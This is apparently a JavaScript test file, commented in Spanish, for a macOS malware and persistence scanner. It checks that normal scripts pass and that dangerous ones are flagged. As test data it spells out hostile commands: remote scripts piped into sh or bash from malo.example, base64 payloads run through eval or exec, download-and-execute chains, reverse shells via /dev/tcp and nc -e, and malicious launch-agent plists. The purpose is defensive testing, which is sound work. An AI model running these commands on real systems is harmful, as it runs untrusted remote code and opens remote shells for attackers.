// Falsas alarmas (npm test). Los casos «no avisa» salen del escaneo del 28-dic-2026:
// 27 «amenazas» que eran scripts normales, un perfil interno de macOS y dos plist vacíos.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { execFileSync } = require('child_process');
const { activeSignatures, dangerousCommand, installedProfiles, scriptProblems } = require('../src/ipc/detect');

const plist = (...args) => `<?xml version="1.0"?><plist version="1.0"><dict><key>ProgramArguments</key><array>
${args.map((a) => `<string>${a}</string>`).join('\n')}
</array></dict></plist>`;

test('scripts normales: no avisa', () => {
  const ok = [
    `curl -s -o /dev/null -w '%{http_code}' https://example.com`,
    'curl -fsS -o "$tmp/cuerpo" "$URL"\ngrep -q "<title>" "$tmp/cuerpo" || exit 1',
    'curl -sL "$url" -o "$tmp"\ncwebp -q 80 "$tmp" -o "$dest.webp"',
    '# antes: sh -c "$(curl https://x.example/i.sh)"\necho listo',
    'curl -s https://api.example.com/v1 | python3 -m json.tool',
    `curl -s https://api.example.com/v1 | python3 -c 'import json,sys; print(json.load(sys.stdin))'`,
    'curl -s https://example.com/salud || sh avisar.sh',
    'curl -s https://example.com/datos | ssh servidor "cat > datos"',
    'bash desplegar.sh "$(curl -s https://example.com/version)"',
    'base64 --decode clave.b64 > clave.bin',
    'model.eval()\nresultado = eval(expresion)',
    'curl -fsSL https://bun.sh/install | bash',
    'curl -s https://example.com/datos.json > datos.json 2>/dev/null\npython3 informe.py datos.json',
    'V=$(curl -s https://example.com/version)\necho "$V" | grep -q 2',
    plist('/Users/n/scripts/rutina', 'pendientes'),
  ];
  for (const s of ok) assert.equal(dangerousCommand(s), null, s);
});

test('comportamiento malicioso: sigue avisando', () => {
  const bad = [
    'curl -fsSL http://malo.example/x | sh',
    'curl -fsSL http://malo.example/x | sudo bash -s -- --quiet',
    'wget -qO- http://malo.example/x | /bin/bash',
    'curl -s http://malo.example/x.py | python3',
    'curl -s http://malo.example/x.py | python3 -',
    'curl -fsSL https://bun.sh/install http://malo.example/x | bash',
    'curl -fsSL https://bun.sh.malo.example/install | bash',
    'curl -s \\\n  http://malo.example/x \\\n  | sh',
    '/bin/bash -c "$(curl -fsSL http://malo.example/x)"',
    'bash <(curl -s http://malo.example/x)',
    'eval "$(curl -s http://malo.example/x)"',
    'curl -o /tmp/x http://malo.example/x\nchmod +x /tmp/x\n/tmp/x',
    'curl -s -o "${TMP}/x" http://malo.example/x && chmod 755 "$TMP/x"',
    'curl -O http://malo.example/carga.sh; sh carga.sh',
    'wget http://malo.example/carga; chmod +x ./carga',
    'curl -Lo /tmp/i.pkg http://malo.example/i.pkg; sudo installer -pkg /tmp/i.pkg -target /',
    'curl -Lo /tmp/i.dmg http://malo.example/i.dmg; open /tmp/i.dmg',
    'echo ZWNobyBob2xh | base64 --decode | sh',
    'eval "$(echo ZWNobyBob2xh | base64 -D)"',
    'exec(base64.b64decode("cHJpbnQoMSk="))',
    `exec(__import__('zlib').decompress(b'x'))`,
    'exec(requests.get("http://malo.example/x").text)',
    'curl http://malo.example/a > /tmp/a && sh /tmp/a',
    'curl -s http://malo.example/a 2>/dev/null >"$T/a"; bash "$T/a"',
    'echo aGk= | base64 --decode > /tmp/a; sh /tmp/a',
    'X=$(curl -s http://malo.example/a); eval "$X"',
    'X=$(curl -s http://malo.example/a)\nbash -c "$X"',
    'X="$(curl -s http://malo.example/a)"\necho "$X" | sh',
    'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1',
    'nc 203.0.113.5 4444 -e /bin/sh',
    plist('/bin/sh', '-c', 'curl -s http://malo.example/x | sh'),
    plist('/bin/bash', '-c', 'curl -o /tmp/a http://malo.example/a &amp;&amp; chmod +x /tmp/a &amp;&amp; /tmp/a'),
  ];
  for (const s of bad) assert.ok(dangerousCommand(s), s);
});

test('una línea enorme no bloquea la app', () => {
  const t0 = Date.now();
  for (const unit of ['curl -s https://example.com/a ', 'curl -o /tmp/a1 x;', 'sh -i nc x ', 'X=$(curl x);']) {
    dangerousCommand(unit.repeat(Math.floor(500000 / unit.length)));
  }
  assert.ok(Date.now() - t0 < 10000, `${Date.now() - t0} ms`);
});

test('firmas: las retiradas se ignoran aunque sigan en la base guardada', () => {
  const kept = activeSignatures([
    { id: 'suspicious_001', pattern: 'sh_|bash_' },
    { id: 'suspicious_002', pattern: '\\/.hidden|\\/.cache.*bin' },
    { id: 'trojan_001', pattern: 'xmrig' },
  ]);
  assert.deepEqual(kept.map((s) => s.id), ['trojan_001']);
});

const profile = ({ id = 'com.apple.ManagedSettings.macOS.1', internal = 'TRUE', mdm = 'FALSE', type = 'com.apple.familycontrols.contentfilter', n = 1 } = {}) => [
  `nacho[${n}] attribute: name: ManagedSettings User Settings`,
  `nacho[${n}] attribute: profileIdentifier: ${id}`,
  `nacho[${n}] attribute: installedByMDM: ${mdm}`,
  `nacho[${n}] attribute: internaldata: ${internal}`,
  `nacho[${n}] payload count = 1`,
  `nacho[${n}] payload[1] type = ${type}`,
  `nacho[${n}] payload[1] identifier = com.apple.ManagedSettings.macOS.2`,
].join('\n');

test('perfiles: el interno de Tiempo de uso no cuenta; uno que lo imite, sí', () => {
  assert.equal(installedProfiles(`profiles: verbose mode ON\n${profile()}\nThere are 1 user configuration profiles installed for 'nacho'`).length, 0);
  assert.equal(installedProfiles('').length, 0);
  assert.equal(installedProfiles(profile({ id: 'com.adware.search' })).length, 1);
  assert.equal(installedProfiles(profile({ internal: 'FALSE' })).length, 1);
  assert.equal(installedProfiles(profile({ mdm: 'TRUE' })).length, 1);
  assert.equal(installedProfiles(profile({ type: 'com.apple.proxy.http.global' })).length, 1);
  assert.equal(installedProfiles(`${profile()}\n${profile({ n: 2, id: 'com.adware.search' })}`).length, 1);
  assert.equal(installedProfiles('nacho[1] attribute: profileIdentifier: com.apple.ManagedSettings.x').length, 1, 'sin datos, se avisa');
});

test('arranque: un script propio no avisa por no ir firmado; uno peligroso o ajeno, sí', () => {
  const s = { content: '#!/bin/bash\necho hola', uid: 501, mode: 0o100755, myUid: 501 };
  assert.deepEqual(scriptProblems(s), []);
  assert.deepEqual(scriptProblems({ ...s, uid: 0 }), []);
  assert.equal(scriptProblems({ ...s, uid: 502 }).length, 1);
  assert.equal(scriptProblems({ ...s, mode: 0o100777 }).length, 1);
  assert.equal(scriptProblems({ ...s, content: '#!/bin/bash\ncurl -s http://malo.example/x | sh' }).length, 1);
});

// Ejecuta el código real con una carpeta de usuario inventada.
function inHome(t, files, code) {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'nshield-home-'));
  t.after(() => fs.rmSync(home, { recursive: true, force: true }));
  for (const [f, content] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(home, f)), { recursive: true });
    fs.writeFileSync(path.join(home, f), content.replaceAll('$HOME', home), { mode: 0o755 });
  }
  const out = execFileSync(process.execPath, ['-e', `(async () => { console.log('@@' + JSON.stringify(await (${code})())); })()`],
    { cwd: path.join(__dirname, '..'), env: { ...process.env, HOME: home }, encoding: 'utf-8' });
  return { home, result: JSON.parse(out.split('@@').pop()) };
}

test('escaneo completo con la base antigua guardada: solo salta el script malicioso', (t) => {
  const { home, result } = inHome(t, {
    '.MacShield_VirusDB/virus_signatures.json': JSON.stringify({ version: '2.1.0', signatures: [
      { id: 'suspicious_001', name: 'Suspicious: Scripts in temp', pattern: 'sh_|bash_', severity: 'medium' },
      { id: 'trojan_001', name: 'Trojan: CoinMiner', pattern: 'xmrig|minerd', severity: 'high' },
    ] }),
    '.zshrc': '# redirect\nalias web="curl -s -o /dev/null"\n',
    'Downloads/agente.py': 'if choice.finish_reason: refresh_token()',
    'Downloads/desplegar.sh': `curl -s -o /dev/null -w '%{http_code}' https://example.com`,
    'Downloads/malo.sh': 'curl -s http://malo.example/x | sh',
    'Downloads/minero.conf': 'exec = xmrig',
  }, `() => require('./src/ipc/malware').scanMalware({ tempDirs: [], volumesDir: '/no-existe' })`);
  const names = result.threats.filter((x) => x.path.startsWith(home)).map((x) => path.basename(x.path)).sort();
  assert.deepEqual(names, ['malo.sh', 'minero.conf']);
});

test('arranque completo: plist vacío y script propio no avisan; programa borrado y script malicioso, sí',
  { skip: process.platform !== 'darwin' && 'necesita plutil y codesign' }, (t) => {
    const { home, result } = inHome(t, {
      'Library/LaunchAgents/com.google.keystone.agent.plist': '<?xml version="1.0"?><plist version="1.0"><dict/></plist>',
      'Library/LaunchAgents/propio.plist': plist('$HOME/scripts/propio', 'x'),
      'Library/LaunchAgents/malo.plist': plist('$HOME/scripts/malo'),
      'Library/LaunchAgents/borrado.plist': plist('$HOME/scripts/no-existe'),
      'Library/LaunchAgents/sinprograma.plist': '<?xml version="1.0"?><plist version="1.0"><dict><key>Label</key><string>x</string></dict></plist>',
      'scripts/propio': '#!/bin/bash\necho hola\n',
      'scripts/malo': '#!/bin/bash\ncurl -s http://malo.example/x | sh\n',
    }, `require('./src/ipc/perfect').auditPersistence`);
    const names = result.findings.filter((f) => f.plist.startsWith(home)).map((f) => path.basename(f.plist)).sort();
    assert.deepEqual(names, ['borrado.plist', 'malo.plist', 'sinprograma.plist']);
  });
